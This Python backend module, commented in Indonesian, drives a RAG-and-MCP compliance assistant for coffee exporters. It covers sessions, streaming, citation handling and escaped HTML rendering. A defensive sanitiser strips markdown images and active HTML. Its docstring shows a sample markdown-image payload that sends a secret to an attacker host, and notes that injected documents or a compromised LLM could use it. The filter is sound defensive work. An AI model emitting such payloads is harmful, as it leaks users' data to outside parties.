"""Milestone 5: inti aplikasi web TobaTrace AI (tanpa ketergantungan pada Gradio).

Modul ini memisahkan LOGIKA dari TAMPILAN (src/ui.py) agar seluruh perilaku penting dapat diuji
otomatis tanpa browser:

* ``Backend``   : memiliki siklus hidup server MCP (stdio), retriever RAG, dan LLM. Memeriksa
                  kesehatan MCP sebelum tiap permintaan dan menyambung ulang bila server mati.
* ``Session``   : riwayat multi-giliran per pengguna. Yang disimpan hanya pasangan pertanyaan dan
                  jawaban akhir (tanpa lalu lintas alat), dipangkas ke N giliran terakhir.
* ``ask_stream``: generator asinkron yang mengalirkan UIEvent (status, langkah ReAct, token jawaban,
                  hasil akhir) sehingga UI dapat menayangkan penalaran SECARA LANGSUNG.
* ``render_*``  : pembuat HTML untuk jejak penalaran, sumber terverifikasi, dan status alat. Semua
                  teks dinamis di-escape (isi dokumen dan hasil alat tidak dipercaya).

Keputusan desain streaming: teks jawaban baru ditayangkan SETELAH lolos verifikasi sitasi
(src/grounding.py), lalu dialirkan per beberapa kata. Dengan begitu pengguna tidak pernah melihat
jawaban yang belum terverifikasi; langkah penalaran dan status alat tetap tampil seketika.
"""
from __future__ import annotations

import asyncio
import hashlib
import html
import json
import logging
import os
import re
import sys
import tempfile
import time
import traceback
import uuid
from collections import OrderedDict
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, AsyncIterator, Optional

os.environ.setdefault("FASTMCP_LOG_LEVEL", "WARNING")  # redam log INFO FastMCP (klien dan server anak) di konsol

from fastmcp import Client  # noqa: E402
from fastmcp.client.transports import StdioTransport  # noqa: E402

from .agent_core import (AgentResult, CompositeToolbox, LocalTool, LocalToolbox, MCPToolbox, ReActAgent,
                         TraceStep, rag_toolbox)
from .grounding import REFUSAL_TEMPLATE
from .llm_clients import DEFAULT_GEMINI_MODEL, Message
from .llm_guard import ObservedLLM, RateLimitedLLM, classify_llm_error, wait_callback
from .offline import OFFLINE_THRESHOLD, DemoLLM, LexicalEmbedder
from .rag import DEFAULT_THRESHOLD, Retriever, index_with_embedder

ROOT = Path(__file__).resolve().parent.parent
log = logging.getLogger("tobatrace.web")

MCP_TOOLS = ["validate_lot", "get_lot_documents", "list_lots", "check_document_validity",
             "trace_document_dependency"]
RAG_TOOL = "search_knowledge_base"
ALL_TOOLS = [RAG_TOOL] + MCP_TOOLS
TOOL_LABEL = {
    RAG_TOOL: "Cari dokumen internal (RAG)", "validate_lot": "Validasi paket lot",
    "get_lot_documents": "Daftar dokumen lot", "list_lots": "Ringkasan seluruh lot",
    "check_document_validity": "Cek masa berlaku", "trace_document_dependency": "Telusuri keterkaitan (UCS)",
}
DISCLAIMER = ("Hasil adalah pemeriksaan awal berbasis metadata dokumen, bukan nasihat hukum dan bukan jaminan "
              "DDS diterima otoritas. Validasi geolokasi di luar cakupan. Anda tetap pengambil keputusan.")


# ------------------------------------------------------------------------------ konfigurasi
@dataclass
class AppConfig:
    mode: str = "demo"                       # "live" (Gemini + MiniLM) atau "demo" (LLM aturan + embedder leksikal)
    model: str = DEFAULT_GEMINI_MODEL
    chroma_path: Path = ROOT / "data" / "chroma_db"
    threshold: Optional[float] = None        # None: 0,45 (live) atau 0,20 (demo)
    rpm: int = 12                            # batas panggilan LLM per menit (kuota gratis Gemini: 15)
    max_input_chars: int = 2000
    max_history_turns: int = 6
    request_timeout: float = 120.0
    tool_timeout: float = 30.0
    stream_chunk_words: int = 3
    stream_delay: float = 0.015
    log_dir: Path = ROOT / "logs"
    max_sessions: int = 200
    session_ttl: float = 3600.0
    demo_latency: float = 0.0                # latensi simulasi LLM demo (detik); hanya untuk latihan


# ------------------------------------------------------------------------------ status alat
@dataclass
class ToolStat:
    running: int = 0
    calls: int = 0
    errors: int = 0
    last_ms: Optional[float] = None
    last_ok: Optional[bool] = None

    @property
    def state(self) -> str:
        if self.running:
            return "running"
        return "idle" if self.last_ok is None else ("ok" if self.last_ok else "error")


class ToolBoard:
    """Papan status alat bersama (dibaca panel 'Status alat'); dipakai banyak sesi serentak."""

    def __init__(self, names: list[str]) -> None:
        self.stats = {n: ToolStat() for n in names}

    def start(self, name: str) -> None:
        if name in self.stats:
            self.stats[name].running += 1

    def finish(self, name: str, ok: bool, ms: float) -> None:
        s = self.stats.get(name)
        if s:
            s.running = max(0, s.running - 1)
            s.calls += 1
            s.errors += 0 if ok else 1
            s.last_ok, s.last_ms = ok, ms


class _BoardedToolbox:
    """Membungkus toolbox untuk mencatat status/latensi tiap panggilan alat ke ToolBoard."""

    def __init__(self, inner, board: ToolBoard) -> None:
        self.inner, self.board = inner, board

    def specs(self):
        return self.inner.specs()

    async def call(self, name: str, args: dict):
        self.board.start(name)
        t0, ok = time.perf_counter(), False
        try:
            res = await self.inner.call(name, args)
            ok = res.ok
            return res
        finally:
            self.board.finish(name, ok, (time.perf_counter() - t0) * 1000)


def _threaded(local: LocalToolbox) -> LocalToolbox:
    """Jalankan alat lokal (RAG: embedding + ChromaDB, intensif CPU) di thread agar event loop tidak membeku."""
    tools = []
    for t in local._tools.values():  # noqa: SLF001
        def make(fn):
            async def run(args):
                return await asyncio.to_thread(fn, args)
            return run
        tools.append(LocalTool(t.spec, make(t.fn)))
    return LocalToolbox(tools)


# ------------------------------------------------------------------------------ sesi
@dataclass
class Session:
    id: str
    created: float = field(default_factory=time.time)
    last_used: float = field(default_factory=time.time)
    history: list[Message] = field(default_factory=list)   # ringkas: user, model, user, model, ...
    turns: list[dict] = field(default_factory=list)        # transkrip untuk ekspor
    lock: asyncio.Lock = field(default_factory=asyncio.Lock)

    @property
    def n_turns(self) -> int:
        return len(self.turns)


class SessionStore:
    """Penyimpan sesi dengan batas jumlah (LRU) dan masa hidup (TTL) agar memori tidak membengkak."""

    def __init__(self, max_sessions: int = 200, ttl: float = 3600.0) -> None:
        self.max_sessions, self.ttl = max_sessions, ttl
        self._s: "OrderedDict[str, Session]" = OrderedDict()

    @staticmethod
    def new_id() -> str:
        return uuid.uuid4().hex[:12]

    def get(self, sid: Optional[str]) -> Session:
        now = time.time()
        for k in [k for k, v in self._s.items() if now - v.last_used > self.ttl and not v.lock.locked()]:
            del self._s[k]
        sid = sid or self.new_id()
        sess = self._s.get(sid)
        if sess is None:
            sess = self._s[sid] = Session(sid)
        sess.last_used = now
        self._s.move_to_end(sid)
        while len(self._s) > self.max_sessions:
            oldest = next(iter(self._s))
            if self._s[oldest].lock.locked():
                break
            del self._s[oldest]
        return sess

    def drop(self, sid: str) -> None:
        self._s.pop(sid, None)

    def __len__(self) -> int:
        return len(self._s)


_CITE_ANY = r"(?:tool:[a-z_]+|[\w\-]*-\d{3})"
_CITE_BRACKET = re.compile(rf"\s*\[{_CITE_ANY}(?:\s*[,;]\s*{_CITE_ANY})*\]")
_CTRL = re.compile(r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]")


def sanitize_question(text: Optional[str], max_chars: int) -> tuple[Optional[str], Optional[str]]:
    """(pertanyaan bersih, pesan galat). Menolak kosong dan terlalu panjang; membuang karakter kontrol."""
    if text is None:
        return None, "Tulis pertanyaan terlebih dahulu."
    q = _CTRL.sub("", str(text)).strip()
    q = re.sub(r"[ \t]{3,}", "  ", q)
    if not q:
        return None, "Tulis pertanyaan terlebih dahulu."
    if len(q) > max_chars:
        return None, f"Pertanyaan terlalu panjang ({len(q)} karakter). Batas {max_chars} karakter; ringkas dahulu."
    return q, None


_MD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_HTML_ACTIVE = re.compile(r"</?\s*(?:img|script|iframe|object|embed|svg|link|style|form|input|meta|base|video|audio|source)\b[^>]*>", re.I)
_BAD_LINK = re.compile(r"\[([^\]]*)\]\(\s*(?:javascript|data|vbscript):[^)]*\)", re.I)


def neutralize_markup(text: str) -> str:
    """Hapus gambar dan HTML aktif dari teks yang tampil di dialog (pertahanan eksfiltrasi data).

    Gambar markdown ``![x](http://penyerang/?d=rahasia)`` atau ``<img>`` membuat browser mengirim permintaan
    jaringan otomatis; teks dari dokumen atau LLM yang disusupi bisa memakainya untuk membocorkan data.
    Tautan http(s) biasa tetap diizinkan (butuh klik pengguna); skema javascript:/data: dibuang.
    """
    t = _MD_IMAGE.sub("[gambar diblokir]", text)
    t = _HTML_ACTIVE.sub("[html diblokir]", t)
    return _BAD_LINK.sub(r"\1", t)


def compact_answer(text: str) -> str:
    """Jawaban untuk disimpan di riwayat: tanpa blok Sumber dan tanpa sitasi.

    Sitasi sengaja dibuang agar giliran berikutnya tidak mengutip ID dari ingatan; fakta baru harus
    diambil ulang dari alat sehingga verifikasi sitasi tetap bermakna pada setiap giliran.
    """
    body = text.split("\n\nSumber:\n")[0].split("\n\n*Sumber:")[0]
    return _CITE_BRACKET.sub("", body).strip()


def trim_history(history: list[Message], max_turns: int) -> list[Message]:
    """Pertahankan max_turns pasangan (user, model) terakhir."""
    return history[-2 * max_turns:] if max_turns > 0 else []


# ------------------------------------------------------------------------------ event
@dataclass
class UIEvent:
    kind: str                       # status | step | token | final | error
    text: str = ""
    step: Optional[TraceStep] = None
    payload: dict = field(default_factory=dict)


# ------------------------------------------------------------------------------ backend
class Backend:
    """Pemilik sumber daya bersama: LLM, retriever, klien MCP, papan status, dan penyimpan sesi."""

    def __init__(self, cfg: AppConfig, *, llm=None, retriever: Optional[Retriever] = None, transport=None) -> None:
        self.cfg = cfg
        self.board = ToolBoard(ALL_TOOLS)
        self.store = SessionStore(cfg.max_sessions, cfg.session_ttl)
        self._llm, self._retriever, self._transport = llm, retriever, transport
        self._client: Optional[Client] = None
        self._mcp_box: Optional[MCPToolbox] = None
        self._lock: Optional[asyncio.Lock] = None
        self.mcp_state = "belum dimulai"
        self.restarts = 0
        self.started = False
        self.limiter: Optional[RateLimitedLLM] = None
        self._tmp_dirs: list[tempfile.TemporaryDirectory] = []
        cfg.log_dir.mkdir(parents=True, exist_ok=True)

    # ---- pembuatan komponen
    def _make_llm(self):
        if self._llm is not None:
            return self._llm
        if self.cfg.mode == "demo":
            return DemoLLM(latency=self.cfg.demo_latency)
        from .llm_clients import GeminiLLM

        self.limiter = RateLimitedLLM(GeminiLLM(model=self.cfg.model), max_calls=self.cfg.rpm)
        return self.limiter

    def _make_retriever(self) -> Retriever:
        if self._retriever is not None:
            return self._retriever
        if self.cfg.mode == "demo":
            tmp = tempfile.TemporaryDirectory(prefix="tobatrace_demo_kb_")
            self._tmp_dirs.append(tmp)
            emb = LexicalEmbedder()
            index_with_embedder(emb, corpus_dir=ROOT / "data" / "corpus", db_path=tmp.name)
            return Retriever(tmp.name, threshold=self.cfg.threshold or OFFLINE_THRESHOLD, embed_fn=emb)
        return Retriever(self.cfg.chroma_path, threshold=self.cfg.threshold or DEFAULT_THRESHOLD)

    def _make_transport(self):
        if self._transport is not None:
            return self._transport() if callable(self._transport) else self._transport
        # Least privilege: server alat hanya menerima variabel yang diperlukan. Klien stdio MCP tidak
        # mewariskan seluruh lingkungan, sehingga GEMINI_API_KEY tidak pernah sampai ke proses alat.
        env = {"FASTMCP_LOG_LEVEL": "WARNING"}
        if os.environ.get("TOBATRACE_DATA_DIR"):
            env["TOBATRACE_DATA_DIR"] = os.environ["TOBATRACE_DATA_DIR"]
        return StdioTransport(command=sys.executable, args=["-m", "src.mcp_server"], cwd=str(ROOT), env=env)

    # ---- siklus hidup
    async def start(self) -> None:
        self._lock = self._lock or asyncio.Lock()
        self.llm = self._make_llm()
        self.retriever = self._make_retriever()
        await self._connect_mcp()
        # Pemanasan: memuat model embedding/koleksi sekarang, bukan pada pertanyaan pertama pengguna.
        try:
            await asyncio.to_thread(self.retriever.search, "pemanasan indeks", 1)
        except Exception as exc:  # noqa: BLE001
            log.warning("pemanasan RAG gagal: %r", exc)
        self.started = True

    async def _connect_mcp(self) -> None:
        self.mcp_state = "menyambung"
        if self._client is not None:
            with _suppress():
                await self._client.close()
        self._client = Client(self._make_transport())
        await self._client.__aenter__()
        self._mcp_box = await MCPToolbox(self._client, timeout=self.cfg.tool_timeout).load()
        self.mcp_state = "terhubung"

    async def _mcp_alive(self) -> bool:
        try:
            if self._client is None or not self._client.is_connected():
                return False
            # ping() tidak didukung server FastMCP ini ("Method not found"); list_tools() ringan (~1 ms)
            await asyncio.wait_for(self._client.list_tools(), 5)
            return True
        except Exception:  # noqa: BLE001
            return False

    async def ensure_ready(self) -> None:
        """Pastikan sistem siap; sambung ulang MCP bila server mati (self-healing)."""
        self._lock = self._lock or asyncio.Lock()
        async with self._lock:
            if not self.started:
                await self.start()
                return
            if not await self._mcp_alive():
                log.warning("MCP tidak merespons; menyambung ulang")
                self.mcp_state = "terputus, menyambung ulang"
                self.restarts += 1
                await self._connect_mcp()

    async def aclose(self) -> None:
        if self._client is not None:
            with _suppress():
                await self._client.close()
        self.mcp_state = "ditutup"
        for t in self._tmp_dirs:
            with _suppress():
                t.cleanup()

    def build_agent(self, llm) -> ReActAgent:
        toolbox = CompositeToolbox(_threaded(rag_toolbox(self.retriever)), self._mcp_box)
        return ReActAgent(llm, _BoardedToolbox(toolbox, self.board), max_steps=6, tool_timeout=self.cfg.tool_timeout)

    # ---- tanya dengan aliran
    async def ask_stream(self, session_id: Optional[str], question: Optional[str]) -> AsyncIterator[UIEvent]:
        """Aliran UIEvent untuk satu pertanyaan. Tidak pernah melempar (kecuali pembatalan)."""
        t0 = time.perf_counter()
        q, err = sanitize_question(question, self.cfg.max_input_chars)
        if err:
            yield UIEvent("error", err, payload={"code": "INPUT"})
            return
        sess = self.store.get(session_id)
        if sess.lock.locked():
            yield UIEvent("error", "Pertanyaan sebelumnya masih diproses. Tunggu sebentar atau tekan Hentikan.",
                          payload={"code": "BUSY"})
            return
        async with sess.lock:
            agent_task: Optional[asyncio.Task] = None
            wait_token = None
            try:
                yield UIEvent("status", "Menyiapkan sistem…", payload={"phase": "prepare"})
                try:
                    await self.ensure_ready()
                except Exception as exc:  # noqa: BLE001
                    log.error("ensure_ready gagal: %s", traceback.format_exc())
                    yield UIEvent("error", "Server alat tidak dapat dihubungi. Coba lagi sebentar lagi.",
                                  payload={"code": "MCP", "detail": type(exc).__name__})
                    return

                queue: asyncio.Queue = asyncio.Queue()
                llm_calls = {"n": 0, "ms": 0.0}

                def on_start():
                    queue.put_nowait(UIEvent("status", "Model sedang menalar…", payload={"phase": "llm"}))

                def on_end(sec, ok):
                    llm_calls["n"] += 1
                    llm_calls["ms"] += sec * 1000

                waits: list[float] = []

                def on_wait(sec):
                    waits.append(sec)
                    queue.put_nowait(UIEvent("status", f"Menunggu kuota API Gemini ±{sec:.0f} dtk…",
                                             payload={"phase": "quota", "wait": sec}))

                wait_token = wait_callback.set(on_wait)
                agent = self.build_agent(ObservedLLM(self.llm, on_start, on_end))
                history = trim_history(sess.history, self.cfg.max_history_turns)
                agent_task = asyncio.create_task(
                    agent.run(q, history, on_step=lambda s: queue.put_nowait(UIEvent("step", step=s))))

                first_event_ms: Optional[float] = None
                try:
                    async with asyncio.timeout(self.cfg.request_timeout):
                        while not (agent_task.done() and queue.empty()):
                            try:
                                ev = await asyncio.wait_for(queue.get(), 0.05)
                            except asyncio.TimeoutError:
                                continue
                            if first_event_ms is None:
                                first_event_ms = (time.perf_counter() - t0) * 1000
                            yield ev
                except TimeoutError:
                    agent_task.cancel()
                    yield UIEvent("error", "Permintaan melebihi batas waktu dan dihentikan. Coba pertanyaan yang lebih ringkas.",
                                  payload={"code": "TIMEOUT"})
                    self._log_request(sess, q, t0, None, "timeout", error="TIMEOUT")
                    return

                result: AgentResult = agent_task.result()
                payload = self._finalize(sess, q, result, t0, first_event_ms, llm_calls, sum(waits))
                # tayangkan jawaban terverifikasi secara bertahap
                shown = ""
                for chunk in iter_chunks(payload["answer_display"], self.cfg.stream_chunk_words):
                    shown += chunk
                    yield UIEvent("token", shown)
                    if self.cfg.stream_delay:
                        await asyncio.sleep(self.cfg.stream_delay)
                yield UIEvent("final", payload["answer_display"], payload=payload)
            except asyncio.CancelledError:
                if agent_task is not None and not agent_task.done():
                    agent_task.cancel()
                self._log_request(sess, q, t0, None, "dibatalkan")
                raise
            except Exception as exc:  # noqa: BLE001 - jaring pengaman terakhir: UI tidak boleh crash
                log.error("ask_stream gagal: %s", traceback.format_exc())
                self._log_request(sess, q, t0, None, "exception", error=type(exc).__name__)
                yield UIEvent("error", "Terjadi kendala tak terduga. Percakapan Anda aman; silakan coba lagi.",
                              payload={"code": "INTERNAL", "detail": type(exc).__name__})
            finally:
                if agent_task is not None and not agent_task.done():
                    agent_task.cancel()
                if wait_token is not None:
                    with _suppress():
                        wait_callback.reset(wait_token)

    # ---- pasca-proses hasil
    def _finalize(self, sess: Session, q: str, result: AgentResult, t0: float, first_ms: Optional[float],
                  llm_calls: dict, waited: float) -> dict:
        sources = build_sources(result)
        labels = {s["id"]: s["label"] for s in sources}
        error = None
        if result.stop_reason == "llm_error":
            err_txt = next((t.text for t in result.trace if t.kind == "error"), "")
            code, msg = classify_llm_error(err_txt)
            error = {"code": code, "message": msg}
            display = f"⚠️ {msg}"
        else:
            body = result.answer.split("\n\nSumber:\n")[0]
            display = neutralize_markup(relabel_citations(body, labels))
            if sources:
                refs = ", ".join(s["label"] for s in sources if s["cited"])
                if refs:
                    display += f"\n\n*Sumber: {refs} (lihat panel “Sumber terverifikasi”).*"
        total_ms = (time.perf_counter() - t0) * 1000
        metrics = {
            "total_ms": round(total_ms), "first_event_ms": round(first_ms or 0),
            "llm_calls": llm_calls["n"], "tool_calls": len(result.tool_calls), "waited_s": round(waited, 1),
            "stop_reason": result.stop_reason, "grounding_ok": result.grounding.ok,
        }
        if error is None:  # simpan ke riwayat hanya jika sukses (agar pengguna bisa mencoba ulang)
            sess.history += [Message("user", q), Message("model", compact_answer(result.answer))]
            sess.history = trim_history(sess.history, self.cfg.max_history_turns)
        sess.turns.append({"q": q, "a": display, "sources": sources, "metrics": metrics,
                           "tools": [t.text for t in result.tool_calls], "error": error,
                           "ts": time.strftime("%Y-%m-%d %H:%M:%S")})
        self._log_request(sess, q, t0, result, result.stop_reason, error=(error or {}).get("code"))
        return {"answer_display": display, "sources": sources, "metrics": metrics, "error": error,
                "grounding": {"ok": result.grounding.ok, "problems": result.grounding.problems},
                "steps": [{"step": t.step, "kind": t.kind, "text": t.text} for t in result.trace],
                "session_turns": sess.n_turns}

    # ---- log permintaan (privasi: hanya hash sesi dan panjang pertanyaan, bukan isinya)
    def _log_request(self, sess: Session, q: str, t0: float, result: Optional[AgentResult], outcome: str,
                     error: Optional[str] = None) -> None:
        rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "session": hashlib.sha1(sess.id.encode()).hexdigest()[:8],
               "q_chars": len(q), "ms": round((time.perf_counter() - t0) * 1000), "outcome": outcome,
               "mode": self.cfg.mode, "error": error}
        if result is not None:
            rec.update(llm_steps=result.llm_steps, tools=[t.text.split("(")[0] for t in result.tool_calls],
                       grounding_ok=result.grounding.ok)
        try:
            with open(self.cfg.log_dir / "requests.jsonl", "a", encoding="utf-8") as f:
                f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        except OSError:
            pass

    def log_feedback(self, session_id: str, index: int, liked: Optional[bool], text: str = "") -> None:
        rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "session": hashlib.sha1(session_id.encode()).hexdigest()[:8],
               "turn": index, "liked": liked, "text": text[:300]}
        try:
            with open(self.cfg.log_dir / "feedback.jsonl", "a", encoding="utf-8") as f:
                f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        except OSError:
            pass

    def export_transcript(self, session_id: str) -> Optional[str]:
        sess = self.store.get(session_id)
        if not sess.turns:
            return None
        out_dir = self.cfg.log_dir / "exports"
        out_dir.mkdir(parents=True, exist_ok=True)
        path = out_dir / f"transkrip-{sess.id}.md"
        path.write_text(export_markdown(sess, self.cfg), encoding="utf-8")
        return str(path)


class _suppress:
    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return True


def iter_chunks(text: str, words: int = 3):
    """Pecah teks menjadi potongan beberapa kata (spasi dipertahankan) untuk efek streaming."""
    toks = re.findall(r"\S+\s*", text)
    for i in range(0, len(toks), max(1, words)):
        yield "".join(toks[i:i + words])


# ------------------------------------------------------------------------------ sumber & sitasi
def build_sources(result: AgentResult) -> list[dict]:
    """Daftar sumber terverifikasi: potongan dokumen (S1..) dan hasil alat MCP (T1..)."""
    cited_chunks = set(result.grounding.cited_chunks)
    cited_tools = {c.removeprefix("tool:") for c in result.grounding.cited_tools}
    out: list[dict] = []
    ordered = sorted(result.evidence.chunks.values(), key=lambda p: (p["chunk_id"] not in cited_chunks, -p["score"]))
    for i, p in enumerate(ordered, 1):
        out.append({"label": f"S{i}", "kind": "doc", "id": p["chunk_id"], "title": p["doc_title"],
                    "doc_type": p["doc_type"], "source": p["source"], "score": p["score"], "text": p["text"],
                    "cited": p["chunk_id"] in cited_chunks})
    seen: set[str] = set()
    pending: dict[str, str] = {}
    for t in result.trace:
        if t.kind == "action":
            pending["name"] = t.text.split("(")[0]
        elif t.kind == "observation" and isinstance(t.data, dict) and pending.get("name") != RAG_TOOL:
            name = pending.get("name", "")
            if name and name not in seen and t.data.get("ok") is True:
                seen.add(name)
                out.append({"label": f"T{len(seen)}", "kind": "tool", "id": f"tool:{name}", "title": TOOL_LABEL.get(name, name),
                            "doc_type": "MCP", "source": name, "score": None,
                            "text": json.dumps(t.data, ensure_ascii=False, indent=2)[:1800], "cited": name in cited_tools})
    return out


def relabel_citations(text: str, labels: dict[str, str]) -> str:
    """Ganti [chunk_id] dan [tool:x] menjadi tautan penanda [S1], [T1] yang membuka kartu sumber."""
    def sub(m: re.Match) -> str:
        parts = [p.strip() for p in re.split(r"[,;]", m.group(1))]
        mapped = [labels.get(p) for p in parts]
        # tautan "#src-S1": diklik -> kartu sumber S1 terbuka dan tersorot (lihat SRC_JS di src/ui.py)
        return " " + " ".join(f"[[{x}]](#src-{x})" for x in mapped if x) if any(mapped) else m.group(0)
    return re.sub(rf"\s*\[({_CITE_ANY}(?:\s*[,;]\s*{_CITE_ANY})*)\]", sub, text)


# ------------------------------------------------------------------------------ render HTML (semua di-escape)
_ICON = {"thought": "🧠", "action": "🔧", "observation": "📥", "guard": "🛡️", "error": "⚠️", "final": "✅"}
_LABEL = {"thought": "Thought", "action": "Action", "observation": "Observation", "guard": "Guard",
          "error": "Error", "final": "Final Answer"}
_e = html.escape


def _short(text: str, n: int = 90) -> str:
    text = " ".join(text.split())
    return text if len(text) <= n else text[: n - 1] + "…"


def render_trace(steps: list[TraceStep], running: bool = False) -> str:
    if not steps:
        return '<div class="tt-empty">Jejak penalaran muncul di sini saat agen bekerja: Thought → Action → Observation.</div>'
    rows = []
    for i, s in enumerate(steps):
        detail = s.text
        if s.kind == "observation" and s.data is not None:
            with _suppress():
                detail = json.dumps(s.data, ensure_ascii=False, indent=2)
        elif s.kind == "action" and isinstance(s.data, dict):
            detail = f"{s.text}\n\nargumen:\n" + json.dumps(s.data, ensure_ascii=False, indent=2)
        if len(detail) > 1800:
            detail = detail[:1800] + "\n…[dipotong]"
        is_last_running = running and i == len(steps) - 1
        rows.append(
            f'<details class="tt-step tt-{_e(s.kind)}"{" open" if is_last_running else ""}>'
            f'<summary><span class="tt-ico">{_ICON.get(s.kind, "•")}</span>'
            f'<span class="tt-no">{s.step}</span><b>{_LABEL.get(s.kind, _e(s.kind))}</b>'
            f'<span class="tt-sum">{_e(_short(s.text))}</span></summary><pre>{_e(detail)}</pre></details>')
    tail = '<div class="tt-running"><span class="tt-dot"></span> agen sedang bekerja…</div>' if running else ""
    return f'<div class="tt-trace">{"".join(rows)}{tail}</div>'


def render_sources(sources: list[dict], grounding_ok: Optional[bool] = None) -> str:
    if not sources:
        return '<div class="tt-empty">Sumber yang dikutip jawaban akan tampil di sini, lengkap dengan skor dan isi potongannya.</div>'
    cards = []
    for s in sources:
        score = ""
        if s["score"] is not None:
            pct = max(0, min(100, round(float(s["score"]) * 100)))
            score = f'<span class="tt-score" title="skor kemiripan {s["score"]:.2f}"><i style="width:{pct}%"></i></span>'
        badge = ('<span class="tt-badge tt-cited">dikutip</span>' if s["cited"]
                 else '<span class="tt-badge tt-read">dibaca</span>')
        cards.append(
            f'<details class="tt-src tt-{_e(s["kind"])}" id="src-{_e(s["label"])}"><summary><span class="tt-label">{_e(s["label"])}</span>'
            f'<b>{_e(s["title"])}</b>{badge}{score}</summary>'
            f'<div class="tt-meta">{_e(s["doc_type"])} · <code>{_e(s["id"])}</code></div>'
            f'<pre>{_e(s["text"])}</pre></details>')
    head = ""
    if grounding_ok is not None:
        head = ('<div class="tt-verified">✅ Sitasi lolos verifikasi terhadap potongan yang diambil</div>' if grounding_ok
                else '<div class="tt-unverified">⚠️ Sitasi belum sepenuhnya terverifikasi, periksa dokumen sumber</div>')
    return f'<div class="tt-sources">{head}{"".join(cards)}</div>'


def render_tools(board: ToolBoard, backend: "Backend", running: Optional[str] = None) -> str:
    icon = {"idle": "⚪", "running": "🟡", "ok": "🟢", "error": "🔴"}
    chips = []
    for name in ALL_TOOLS:
        st = board.stats[name]
        state = "running" if name == running else st.state
        ms = f" · {st.last_ms:.0f} ms" if st.last_ms is not None else ""
        kind = "rag" if name == RAG_TOOL else "mcp"
        chips.append(
            f'<div class="tt-tool tt-{state}" title="{_e(TOOL_LABEL[name])}"><span>{icon[state]}</span>'
            f'<div><b>{_e(name)}</b><small>{_e(kind.upper())} · {st.calls} panggilan'
            f'{f" · {st.errors} galat" if st.errors else ""}{ms}</small></div></div>')
    ok = backend.mcp_state == "terhubung"
    pill = (f'<span class="tt-pill {"tt-ok" if ok else "tt-bad"}">MCP: {_e(backend.mcp_state)}</span>')
    quota = ""
    if backend.limiter is not None:
        used, cap = backend.limiter.usage()
        quota = f'<span class="tt-pill">Kuota LLM: {used}/{cap} per menit</span>'
    elif backend.cfg.mode == "demo":
        quota = '<span class="tt-pill">Kuota LLM: mode demo (tanpa API)</span>'
    rest = f'<span class="tt-pill">pemulihan: {backend.restarts}×</span>' if backend.restarts else ""
    return f'<div class="tt-tools"><div class="tt-pills">{pill}{quota}{rest}</div><div class="tt-toolgrid">{"".join(chips)}</div></div>'


def render_session(sess: Session, cfg: AppConfig) -> str:
    model = "LLM aturan (demo)" if cfg.mode == "demo" else cfg.model
    return (f'<div class="tt-sess"><div><b>ID sesi</b> <code>{_e(sess.id)}</code></div>'
            f'<div><b>Giliran</b> {sess.n_turns} (konteks: {min(sess.n_turns, cfg.max_history_turns)} terakhir)</div>'
            f'<div><b>Model</b> {_e(model)}</div><div><b>Mode</b> {_e(cfg.mode.upper())}</div></div>')


def render_status(text: str, kind: str = "info", turn: Optional[int] = None) -> str:
    """Baris status. ``role=status`` + ``aria-live`` agar pembaca layar mengumumkan perubahan;
    ``data-turn`` menandai giliran yang selesai (dipakai uji E2E)."""
    if not text:
        return ""
    t = f' data-turn="{int(turn)}"' if turn is not None else ""
    return (f'<div class="tt-status tt-{_e(kind)}" role="status" aria-live="polite"{t}>'
            f'<span class="tt-dot" aria-hidden="true"></span>{_e(text)}</div>')


def render_header(cfg: AppConfig) -> str:
    if cfg.mode == "demo":
        mode = ('<span class="tt-mode tt-demo">MODE DEMO</span>'
                '<span class="tt-modenote">Jawaban disusun oleh LLM berbasis aturan (bukan Gemini) untuk latihan tanpa API. '
                'Alat MCP, RAG, solver, dan verifikasi sitasi tetap nyata.</span>')
    else:
        mode = f'<span class="tt-mode tt-live">LIVE</span><span class="tt-modenote">{_e(cfg.model)} · RAG MiniLM · MCP FastMCP</span>'
    return ('<div class="tt-header"><div><h1>☕ TobaTrace AI</h1>'
            '<p>Copilot kepatuhan EUDR untuk eksportir kopi arabika Sumatera</p></div>'
            f'<div class="tt-modebox">{mode}</div></div>')


def export_markdown(sess: Session, cfg: AppConfig) -> str:
    lines = [f"# Transkrip TobaTrace AI", "", f"- Sesi: `{sess.id}`", f"- Mode: {cfg.mode}",
             f"- Model: {'demo (aturan)' if cfg.mode == 'demo' else cfg.model}",
             f"- Dibuat: {time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(sess.created))}", "",
             f"> {DISCLAIMER}", ""]
    for i, t in enumerate(sess.turns, 1):
        m = t["metrics"]
        lines += [f"## Giliran {i}", "", f"**Pertanyaan:** {t['q']}", "", f"**Jawaban:** {t['a']}", ""]
        if t["tools"]:
            lines.append("**Alat dipanggil:** " + "; ".join(f"`{x}`" for x in t["tools"]))
        for s in t["sources"]:
            if s["cited"]:
                lines.append(f"- [{s['label']}] {s['title']} (`{s['id']}`" + (f", skor {s['score']:.2f}" if s["score"] is not None else "") + ")")
        lines += ["", f"_{m['total_ms']} ms · {m['llm_calls']} panggilan LLM · {m['tool_calls']} alat · "
                      f"sitasi {'terverifikasi' if m['grounding_ok'] else 'BELUM terverifikasi'}_", ""]
    return "\n".join(lines)
